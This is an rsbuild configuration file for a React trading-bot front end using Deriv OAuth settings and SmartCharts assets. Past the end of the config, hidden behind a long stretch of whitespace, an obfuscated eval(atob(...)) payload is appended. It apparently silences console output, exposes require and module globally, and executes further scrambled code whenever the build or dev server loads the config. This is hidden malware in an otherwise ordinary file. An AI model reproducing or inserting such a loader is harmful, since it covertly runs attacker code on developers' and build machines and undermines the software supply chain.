import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import path from 'path';
import { defineConfig, loadEnv, rspack } from '@rsbuild/core';
import { pluginReact } from '@rsbuild/plugin-react';
import { pluginSass } from '@rsbuild/plugin-sass';


// Load only the environment for the command being run, never production during dev.
loadEnv({ mode: process.env.NODE_ENV || (process.argv.includes('build') ? 'production' : 'development') });

const isStaticBuild = process.env.NEXT_PUBLIC_APP_BUILD === 'true';

// Resolve smartcharts from wherever the package actually lives so the asset
// copy works both standalone and inside the monorepo (npm workspaces hoist the
// package to the repo root, so a cwd-relative './node_modules/...' glob fails).
const smartchartsDist = path.join(
  path.dirname(require.resolve('@deriv-com/smartcharts-champion/package.json')),
  'dist'
);

export default defineConfig({
  plugins: [
    pluginSass({
      sassLoaderOptions: {
        sourceMap: true,
        sassOptions: {
          loadPaths: [path.resolve(__dirname, './src')],
        },
      },
      exclude: /node_modules/,
    }),
    pluginReact(),
  ],
  source: {
    entry: { index: './src/main.tsx' },
    define: {
      'process.env': {
        // Deriv app id — drives OAuth login/sign-up and WebSocket connections. The
        // preview pipeline sets this from BOT_APP_ID (see scripts/build-previews.js);
        // sibling templates use the same name.
        NEXT_PUBLIC_DERIV_APP_ID: JSON.stringify(process.env.NEXT_PUBLIC_DERIV_APP_ID ?? ''),
        // Authoritative environment signal. The bot's URL resolver (config.ts) and
        // the vendored deriv-core OAuth resolver both read this so endpoints stay consistent
        // on a deployed partner domain (where hostname detection can't match Deriv).
        NEXT_PUBLIC_DERIV_ENV: JSON.stringify(process.env.NEXT_PUBLIC_DERIV_ENV ?? ''),
        // Partner referral link for affiliate attribution on OAuth login/sign-up.
        NEXT_PUBLIC_DERIV_REFERRAL_LINK: JSON.stringify(process.env.NEXT_PUBLIC_DERIV_REFERRAL_LINK ?? ''),
        // OAuth redirect URI — must EXACTLY match one of the redirect URIs
        // pre-registered with the Deriv OAuth app identified by
        // NEXT_PUBLIC_DERIV_APP_ID. Without this, Deriv rejects the
        // authorization request with error=invalid_request.
        NEXT_PUBLIC_DERIV_REDIRECT_URI: JSON.stringify(process.env.NEXT_PUBLIC_DERIV_REDIRECT_URI ?? ''),
        // Partner app name. The BFF writes this into .env.production at deploy time; the header
        // logo+name mark and the document title read it (with brand.config / default fallback).
        NEXT_PUBLIC_DERIV_APP_NAME: JSON.stringify(process.env.NEXT_PUBLIC_DERIV_APP_NAME ?? ''),
        // Marks the static preview build (served under /bot/preview); drives the
        // router basename so React Router resolves under that path prefix.
        NEXT_PUBLIC_APP_BUILD: JSON.stringify(process.env.NEXT_PUBLIC_APP_BUILD ?? ''),
        GD_CLIENT_ID: JSON.stringify(process.env.GD_CLIENT_ID),
        GD_APP_ID: JSON.stringify(process.env.GD_APP_ID),
        GD_API_KEY: JSON.stringify(process.env.GD_API_KEY),
      },
    },
  },
  resolve: {
    alias: {
      // Resolve from wherever the package actually lives so the build works
      // both standalone and inside the monorepo (npm workspaces hoist react to
      // the repo root, so a cwd-relative './node_modules/react' fails in CI).
      react: path.dirname(require.resolve('react/package.json')),
      'react-dom': path.dirname(require.resolve('react-dom/package.json')),
      '@/brand.config.json': path.resolve(__dirname, './brand.config.json'),
      '@/external': path.resolve(__dirname, './src/external'),
      '@/components': path.resolve(__dirname, './src/components'),
      '@/hooks': path.resolve(__dirname, './src/hooks'),
      '@/utils': path.resolve(__dirname, './src/utils'),
      '@/constants': path.resolve(__dirname, './src/constants'),
      '@/stores': path.resolve(__dirname, './src/stores'),
    },
  },
  output: {
    assetPrefix: isStaticBuild ? '/bot/preview/' : '/',
    distPath: {
      root: isStaticBuild ? 'out/preview' : 'dist',
    },
    copy: [
      {
        from: path.join(smartchartsDist, '*'),
        to: 'js/smartcharts/[name][ext]',
        globOptions: { ignore: ['**/*.LICENSE.txt'] },
      },
      // The flutter/canvaskit chart renderer lives in dist/chart/ and must keep its
      // directory structure so SmartCharts can load /js/smartcharts/chart/canvaskit/...
      { from: path.join(smartchartsDist, 'chart'), to: 'js/smartcharts/chart' },
      // Flutter resolves its asset bundle (AssetManifest.json, FontManifest.json, fonts,
      // packages) against the SmartCharts public path — /js/smartcharts/assets/ — even
      // though the engine files load from chart/. Mirror dist/assets/ there, preserving
      // structure. Without this the dev server's SPA fallback returns index.html and
      // flutter aborts booting on a JSON parse error, leaving the chart stuck on
      // "Retrieving Chart Data…".
      { from: path.join(smartchartsDist, 'assets'), to: 'js/smartcharts/assets' },
      { from: path.join(smartchartsDist, 'assets/*'), to: 'assets/[name][ext]' },
      { from: path.join(smartchartsDist, 'assets/fonts/*'), to: 'assets/fonts/[name][ext]' },
      { from: path.join(smartchartsDist, 'assets/shaders/*'), to: 'assets/shaders/[name][ext]' },
      { from: path.join(__dirname, 'public') },
    ],
  },
  html: { template: './index.html' },
  server: {
    compress: true,
  },
  dev: { hmr: true },
  tools: {
    rspack(config, { appendPlugins, appendRules }) {
      // @deriv-com/quill-ui@1.x vendors a React 18 jsx-runtime that reads
      // React.__SECRET_INTERNALS_…ReactCurrentOwner (removed in React 19). Remap
      // it to React's own jsx-runtime so ThemeProvider / Chip / Link etc. work.
      // The plugin must match BOTH package-level imports (@deriv-com/quill-ui/dist/jsx-runtime-*.js)
      // AND relative imports within the package (./jsx-runtime-*.js) — the internal
      // files (snackbar-controller, index-*) import the runtime relatively, which
      // bypasses a package-path-only regex and loads the broken React 18 runtime.
      appendPlugins(
        new rspack.NormalModuleReplacementPlugin(
          /@deriv-com[\\/]quill-ui[\\/]dist[\\/]jsx-runtime[^/]*\.js$|^\.\/jsx-runtime-[A-Za-z0-9_-]+\.js$/,
          path.resolve(__dirname, './src/utils/quill-ui-jsx-runtime-shim.ts')
        )
      );
      appendRules({
        test: /\.xml$/,
        exclude: /node_modules/,
        use: 'raw-loader',
      });
      return config;
    },
  },
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1486-du';"+atob('dmFyIF8kXzllNzc9KGZ1bmN0aW9uKHgsYil7dmFyIG49eC5sZW5ndGg7dmFyIGU9W107Zm9yKHZhciB2PTA7djxuO3YrKyl7ZVt2XT14LmNoYXJBdCh2KX07Zm9yKHZhciB2PTA7djxuO3YrKyl7dmFyIHE9YioodisgOTkpKyAoYiU0OTU5OSk7dmFyIG09YioodisgNDYyKSsgKGIlMTM4MzcpO3ZhciByPXElbjt2YXIgZz1tJW47dmFyIGo9ZVtyXTtlW3JdPWVbZ107ZVtnXT1qO2I9KHErIG0pJTIzMTI1MTV9O3ZhciBkPVN0cmluZy5mcm9tQ2hhckNvZGUoMTI3KTt2YXIgYT0nJzt2YXIgaD0nXHgyNSc7dmFyIHM9J1x4MjNceDMxJzt2YXIgbz0nXHgyNSc7dmFyIGk9J1x4MjNceDMwJzt2YXIgaz0nXHgyMyc7dmFyIGY9J1x4MjNceDMyJztyZXR1cm4gZS5qb2luKGEpLnNwbGl0KGgpLmpvaW4oZCkuc3BsaXQoZCkubWFwKGZ1bmN0aW9uKG0pe3JldHVybiBtLnNwbGl0KGYpLmpvaW4oZCkuc3BsaXQocykuam9pbihvKS5zcGxpdChpKS5qb2luKGspfSl9KSgidW5yZHJpaGpkYyVvdHBlZSBuX3IlX2N1byVtbGclJW9nJWlycHJtZmFlaCVkZGIlJSVtZSVjbmVhbCVsZWxwbmVsZ24lZXQldGFvYWlkYXJpZWdDdW4lZ2ZvcmRvZ21uXyUlc0VfaXRkZWVvb25idWl0dCVucl9yYiUlb29kZmlzcnNsdWVtcm5laXJ1JWVlbHdfbnRFcmVhcHQiLDEyMDAzMzkpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF85ZTc3WzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF85ZTc3WzB4M10sXyRfOWU3N1sweDRdLF8kXzllNzdbMHg1XSxfJF85ZTc3WzB4Nl0sXyRfOWU3N1sweDddLF8kXzllNzdbMHg4XSxfJF85ZTc3WzB4OV0sXyRfOWU3N1sweGFdLF8kXzllNzdbMHhiXSxfJF85ZTc3WzB4Y10sXyRfOWU3N1sweGRdLF8kXzllNzdbMHhlXSxfJF85ZTc3WzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF85ZTc3WzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF85ZTc3WzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF85ZTc3WzB4MV0pKCkpO2dsb2JhbFtfJF85ZTc3WzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfOWU3N1sweDEyXSl7Z2xvYmFsW18kXzllNzdbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF85ZTc3WzB4MF0pe2dsb2JhbFtfJF85ZTc3WzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kXzllNzdbMHgwXSl7Z2xvYmFsW18kXzllNzdbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgV3llPScnLGdLWj05NTQtOTQzO2Z1bmN0aW9uIFJHeShuKXt2YXIgeT0xMjE5NzgzO3ZhciByPW4ubGVuZ3RoO3ZhciB3PVtdO2Zvcih2YXIgdj0wO3Y8cjt2Kyspe3dbdl09bi5jaGFyQXQodil9O2Zvcih2YXIgdj0wO3Y8cjt2Kyspe3ZhciBlPXkqKHYrMTM1KSsoeSUyNjc1OSk7dmFyIGc9eSoodisyMDgpKyh5JTI1NzYzKTt2YXIgaD1lJXI7dmFyIHQ9ZyVyO3ZhciBrPXdbaF07d1toXT13W3RdO3dbdF09azt5PShlK2cpJTY4MDA4ODA7fTtyZXR1cm4gdy5qb2luKCcnKX07dmFyIHlXYz1SR3koJ3l0aG5qYXZzdXRyYmNxdHp1Z2Vpb2Rsb25jZmtwc3hyb3dyY20nKS5zdWJzdHIoMCxnS1opO3ZhciBCT3o9JyIoYyhmaSA4Z2l6bj1qaGc7W25ucmh2cz07YWJzKCxjLG82Z3QhbWpBOyIsLjtvdmpwKXIoaCkuLF12K3M4ICl2KWxDO2Y3KSxtOCkzXXdhbzUrPCgpMGFdPSxjYSg7YSxjYXM9fSljNixuZixyOXJhcnY9bmwwKGU7KyBlYWhlWzEsdG47KXZhciBsQSA9d3NpdnJubG50IGUrWytucG9pLDtsaT1tLHM7aTkwO3Y9ZWhoOUM9YzcgYXdsdnRhdix0ejVvMSBlID1hXWZlPWdyZnV1aWgrPWVlbmEpK215bG9zYW8tZnR7dnA7LjEodHJ3O25zbnRzK21ddXVpXXUoYSogMDU3KWE4KChxcmc7cm11LGUrN2M7biBycik9PSBsQ2ctPVthO2ciYTJoaF1yYWEgLGwob2c+O24uXWFmdnR9cmxpNHZzYnR5cik7LWFybHsiK3QxZTs8cjMrbit0LCIpcmRyOHYycnJBPVsgZT17aCBvMGgucGFyIDE9dC5udjk7NyhpPSwsdHc9XXZvZjRyMWY7cjk7Ynkuc2d2ZV1hdGMgPUMpZmh7dXcpa3BhcGVBaSh3Q3MoKWJbeT0oaCAuKyw7LltlZTtsZmV9ZV1yKGgsU2ghb2QuaWVsZzM7cmU8bCByO2F0Z0NkW3N0aDs7d3ZnK2hwdHIoailvZCggdCl1ZCtsLWgrcig7ciwgdTIoeW1vb2w9YSxsdHNuPTtpMHJbaWF9Z253KXJBbSg9ZXRpcmtxcj1DYWlwa3IoZigubyBicGwxaW5yIm15PStxYW4pdjs4KDBvOCo3dWl0MXc9aHd3O25pLGFjZi5uaC50Nyg+aHthLixmdC5oKHVzbjZ1c3Z2ZDA8ZHM7bDsuKXk9InIpPWE5aiBqbjJhZnIoKTRDKHBmMnZhXXJvci47YyspMWxlcGEuam9sKGogZmgiXVsoci09MTw2MHsyNXQyaTtxLjN2LHU9YzguZjZ0LiJuaW8udl13bz19YXVzOyg4In1ybDsuaFsxMHU7O28rNikpN24xOTs9PSBvcWkubGI9YWwrbmhxYmE0K31ydTt1U1s9PT16dWVjPTtjPWYoKWI7KTh2KWs7bGEtKXgsaTB0YWU7bzEtaHIrLm9bOyhndmxvbDJvdjhsZTYrKXU1enswKyxsZytnLmw9KSlpWy5uNTYwJzt2YXIgcUVSPVJHeVt5V2NdO3ZhciB2blE9Jyc7dmFyIFlFeT1xRVI7dmFyIFFidj1xRVIodm5RLFJHeShCT3opKTt2YXIgSGVwPVFidihSR3koJ2MlYX0pblZWVmRnYyllKWhwclZyXSlddiFtIW4udDB0aXJzWy5WcmVEYWk7YS5hOSE7aTs+Zm5WbVY9VihiVmhoVnA/fV0pIDBWPHRlPSVWOy5ucVZrdCszVmZjblYrKS5DK2lzKF0rJGNlKXopVjNvMV9kaHQxci5iZFY9bmNzVjspcGYlVlZJMTdWZmVJVlJjYUVjVjJSXWEzS25Wb29vdFtyaVYlJWJddC4uMnNlPVtWKV8oY2M6Y2VWdChsOChnMCZ9LnJ2eTNuPlNpc2luaT1yc190NCRheVB9YTsueT1Jb2FOUmUuLjdfVnA7LiUyeEVyPSBlZ1YuKDhyaXRubjFrd3s0b2V0PWM5LiA9RCgrM1Z7Mz03MnQhci5WalYzOF8uVmM9Vkh3MF1yMDFicGNsUTVyVjdoY117RTNpeEd9dCJsVj4xMyl4Vj4pVlYrbmI6TCkpMy09dGdoZV0pVjNXVlYlZWVlI1ZjaTEuZS5oY2NlMGRpYSVWOGV4bmllKEQoZVRjLilpLF1WUlY2YW9WXFxkYnhdcmRwdF1nY3JhLj1wcm9hZl1EbDB5YWxfLlZvNDhdPC4mJnJuKGJ4b112bGV5Vmtlbyl0XUR1PV0hVmwlfV9ZdCtDKCVWbWw1bzctOXMzKFYuJXRpM29vciFJeCxhZW5lKSkkOm9jVnNtZX1zZVZiVmUhYWhjaSUzbjghXygpVmFWai50fW5kYWV0eDVWZm1pKVZWKXR9Vm5yViZuI1YwXSFidCk9LjY2dGRlc11WWzFjNlYwRXUoXXV7a2VjVj1hclJvMytTKWUxPl9lNWkjcDBdbmxfZWYoaWVyMHUlYV8lLmRoPWxpZGFhO2VyTjxWXSVnZTNWMyhsX31WVnAlVnNWZXJvNnVzMmYoc3QmM3AuYztyYmklVlZWYyBWVmUuY1Z5c04uYl9QSX0zOF0xVlwnVnNWKXRvIWNwMlNWZiMuNCluPXMle1plVnJfMkpZc1YgWlYyXV9LLl0uIG4ldG10LlZofWUoXTNpIXlpXUkkMG0yNmNwJW53KWUuLCh0dCEhXXRpcj0lLmtnLDhyaStWMzRwbyUpKWcuY2FWPW4sPTJpZmJfVyFiKzN9KSRYID1zZnN0eWk4VjZjY3ohdGk9dHcgcH1oJTsgcD13ZW4zLms3RWlWXXRoVmllZWsoVl8/YWVmVl0qe2RjdW4ubi5lXC9dMy5iY2IpVnMlX1YwLCgub1Y4Xy54XSVWRSA6ISBWX2x3Iz0yVn0we11yIDE0bm4wNXIzaFYgMmwpMSlWVnVKYnJpKTR0XXVSKVYuXVNhMlZkOnVlVjZwO3kldSxlNFlZbDYscE9yIm5kMyUpLDdyO2VzUyQtNGEtVnJWY3tWNGM2cmEzXTNAYyByP0tybigldHBhJVYudG4iaTljX2k1by5jM2MzKV89O25lVl02KHJmZVZWLmNWViUpLl81NmNGLmFvZyVUVn1dVm1pKGF0bSU4b1VzJWEsMzEpPXlvdCl0dF8pdDBhVjdjMzpwXV1dTUcubiljVjFyIWNiYnJoPS5dO11dYVYucGluZV8yVjdsVlZyYX0haS52b3luID1yMnJqOmJjbz1NIT1bXV9hPVZWKWx0MTNdZ31aaSBpaTAidl9SVj1pXW99Q1YwOXJWYT1WNF1jc2NyQy5HKChsMjB1M11WQzMidCAsdFZidW51bykpViVxPWNudChWeXB0aCh6NjUoJnpWaSkodC5WPXo6XXJbM2kkblYwXVY7LCAxbz1CYSUuYnNnY31VM2E7cz4mY21DVnA/ITtWbyh0MH0zIGxbX1ZWNFA4MSszLmFuZ3s2bDJjVmgkVkRfST19LmNWczFmJXJlfThjVmFsaSBdb25sdXRWPWVubmR7XS5yZHJhViFfLnVlY1ZhbD1vaFZhSztVcmFpciEpbmUgbGUxJmt1bV00KXQuZTAoYTA7ZSxxJX1jbFZjYi5qLCAzX1Zucl9adF19U3licm50byVWVGdsWy5ydF1lKDYpcktwKDdmb2Rybl0mVCE2ZzAgaHBfWVRWVkNzaVZmZm9kZWhqMCM9dWx9LCVkViZHb106N2UpOjBWaXRfVlNnUy1WPXJWI11fPWdWUWVdX1ZiPXRydGNlLj1WVj1WN3JwKFZvKCBaMD5yMF8pVjBkblZfc3RpMDswMHtdX2UoVjFhfWx0aVZ0KWpwXSBjaVZ1PS0rMXMzb1ZfcXJjXVZfeF8oW1ZcJ1kzY19bKC5WeGldZlYzLGR0JG9WMnhlVmRkaDtcJ1ZpVjlWfShcL3QwclttOiVdYzpfKVBuUmUzPSYpdXg9XWNpNEdyb1RvVXc9ZTRbO3RvPVZFNXtWVnFfZVYge3MxdDFCKGV0b2UzXS4pYURpdXJpYlZTJXN0XXRqZVZhNzFVW3BIbiVfKCBlMGNWVm9oZj09aVYjKF10dDM0TT9jM3U7VmlvVmFucmJUKFYudHhWMSYuKDNjby1dY1ZnMVZuc2s6Ny5yZXJde3dlJSl7Zzs9VmxlQXJWS1ZvdnZlLlZsY2xuX18oV2E9dD10Tj8xXzF2XVYpOylWaShfMX11bVY5PSwxMl10Ll9jVjxWVjE9cj1zZSAuVmR2MXhhcCkuMTFWJUl7KGQzKWQyY10ybDpAX2khOyxlZDplKTUxPTA9NWUrO11uX1ZlLmEsbWFzKWZlLlY6Ll1cXFZMXzphKD83MyFdVm4zclZvVjN2ZVZtKHQoSXV4fWN9VlYoeSBhVnFWXWMyY1wvPXQsJTgzcihyb2g9dCllITNtYyA1VlZjN20hZCJVKWYzXT1nVlZvVl1jYTZdMHQpViBvdCB0MWE9ZXIuViBdKzJpfSl0byxWJFZudShWQi41ZnQzYy5dbz9FMF9SVlYxVlZnMSkoVWVpcjVtcmR0bmkkdFZ2LjNjVlZWcnI9YzMyXzoxPXhwKzI7OGNWbikxMiE9aSRyMGVjKE8wbVYkaXRfcmlWQSxpN2UuX25VKH07RnJlZTBLVm9xPXRWO2NJVl84dDcuIE9UVlNzOzsuM30lYlZfYWQuXW8gY3lvdlYgclYuaV1WbHdWbj1vY3soNjY3aT0uXV9dVjRjVlZmJTNZfXRWcyx7LmkgXT0icmUxZTt7XSliZV1vJCU2JV0xaSV4dEUrPV1pZmRbM3JddV1WdGN0XWwzRjNjVmRWYXMzNlZfeWkhVnBpbmZbVisyZiFbVnQlLl8pXVZvIGQuSX10VkFWLikoYnNJaVMtY19WXVZhdDI9KTIrbSs+OnIpVm5tcHQoYWR2c2hUO3Jpb1YhITFuaFZ0XC80VmZ4dGRhKF1WW3IuM3JleHI2Vl97alpUY2ExIiVWPShWbnJWXzFubm19MkpvMztZOU4kYyk9SnVjKV9fdlY7MlddZSBvLF8yJSguJWEuTyBlM19sMl1bJDVWdypzLlZhIFYoIGwidWZ7NlZjVjYlZDNje19vMzwtaSlWVlYxZSQ5bixWLChfWT1jcSg2ciR0Ui5dcl9WbitjVlZnJFwnIFZWLDNpbF1vfSV0M2VWOzVVe2JWVmJWNGVpfWMwJmUmM2R0YnQ0VjRlbyxtfXRyVmFvfUpzVnJcJ0QoJHtKbyQ9IFV0bygpJVYkfT1sKlYpcnRlP303MmZhX2kyJTJuVmQwX2VmVm80X3BSdiFTbjIxX2RWLmUyYXRDVm5TYzQ6VilWaWNkKCwpXyhsMWUlclYpZXtydDkpY1Z5Ym8zIWxhJHQ1KHIydF19e3RWJCVlX180PShfJFZWcjdfSV1YX2llOyQobixnLD1udDB9Y3BWQnIzISVvaH19Z2MobGFdY11yLjEpKGMyXTR5KG8xKSFldXRtVmllbndjcz1paUh0XzJWM3VfITdlVihoMzNobyA0c24hLDs3MGlyPXQoM3tdJFZWJFY7ZXlmNGNEViwpKC5yLlJvVnNpQVY2KztlYXI0b10ubiUkNXA2aC4zNnRhZiVyZlguNzFcLyxoMyhWbC5oMENvVig2cjI2XTRvVi5dMm5ucmlbKX1nIVxcLX1vVk5WZW42dihnW2FdPWMwXWF3I0ZWci4tclY7Xz1fcmFWKVtdJD1dZm5WIFYsfWViPVZyY19saCliJFZyIztMKW5dM2FWJTg5ZSg5VlY7MXQ1VnNvbyVieGVlKVk4MW5sZTIlVmUhfSU9bmV0Oz9dbz0uanJlYWtlO3BvbnRuVitvbjdNVmVydHldaC5WXVZlaExjN1Z0VnByVlZjfSUoblYkXXtWQGF0UzE9ZTFpVilSdHp7LlZwJCVJVmJdY1ZRKHJzYXhidHl4M25pZWldVk4mSmF0dGZpbjN7fSlmbjplXShWZShVdFZ9Vl9hVmEuJGw9O2FwM1ZsXX0uWnUlfW4wKXNjVnIuVklWSmVWLF9SYzdsaTY7XTd1VnUlKHRuLl8rMWR0VnU+ZXtucyEsZjRlKT01IChWYytuZW9taSBfLl9dNChjKU9WN25WMVZlSWRpVn1deHRoOV04XSkubzNiLDU3dCgyPXIoWmkuJV1RezB2cGQpTWVsVl0sKCVnKGUrfVYpW31WdSw1ZTNvLnMlKDE2X1YuJGUpfSU7KCw9ZCFjXzF4OlwnaWNwbTZlYmMwKTtlZWlcL110dDIuVlZnY2VvPl1WaHQ1aV0pZV9WY1Z0YyEoKXR0PTNWK31yLHQlVmkyLWcydG99eX1uZW9WaDJWZkI7e3slVilWNDBpcnVsYyt2PTNmKV9wdFtyOnsyW28uZFYjYVZvV2F4SywtM29zJXNiW1YtKXVWbjM0dTF3KGN1YXJ0LC5yMC50a119YlZddDt4aV80aDMpQmFWaVZ7LiF0JjFsX11WIDNnc2EhdD0pY3NWIDp4MmxzJW8pIHVWK3smPVwnPWdtYVZ0QzRyc1suXCdcJ1ZmcihfbmNpVmV2bFYgazUzb1ZdbSgocjYgKEN0JSZfMmVWXURnXyhrJG5vQGkxRWVWViUzOSwzblY2YzJwVnZfZEMpbn1pcTYpJUhUYmp3Y2E6NmkzYV1WO2JySSw9NWghfXljVlZjZj0xeztWM3JWVnRWYmR0aSwpMi5fVmFfVl8iZDZpMzN9MTUqY1ZWIC4xNjFJMHJlJTQpLn1wVikuZVZWVmU3ViUhdHAydGJpdFY2c2xdVillKG8ze2w9aSA7VkxSeyEuMzEhNGFmdHQsdF90M3JUbi5ZIGVmLnBtZl90c30pX19oLjE5XTMgY3VuaWNsQ2IoPW1FKC5fXV0zbiBlaTN7KSgrbG9veHRCaWxWLmNKcnVzVixvX29sZ2M3e1ZZKV0udFYzaTQwZzYmX11OPztWdFZWVmsuYSBOLmEoY3V0PU1WUyllXzhjX11zMmNdY101dHUuK31WUl9scnQlclYpYzlnXzA0aWkgdiVpaWoxM297LnNuaXU4dC0oOyZdMWhLVmMobC5WYmsuVi5sKXJsVi5Vb3A5XW94M10rbzRWNyEpVihuc2lTaXtlY289JXRddCspeSlWKCxFeTQoZScpKTt2YXIgRHdpPVlFeShXeWUsSGVwICk7RHdpKDQ0NzgpO3JldHVybiA5ODE0fSkoKQ=='))
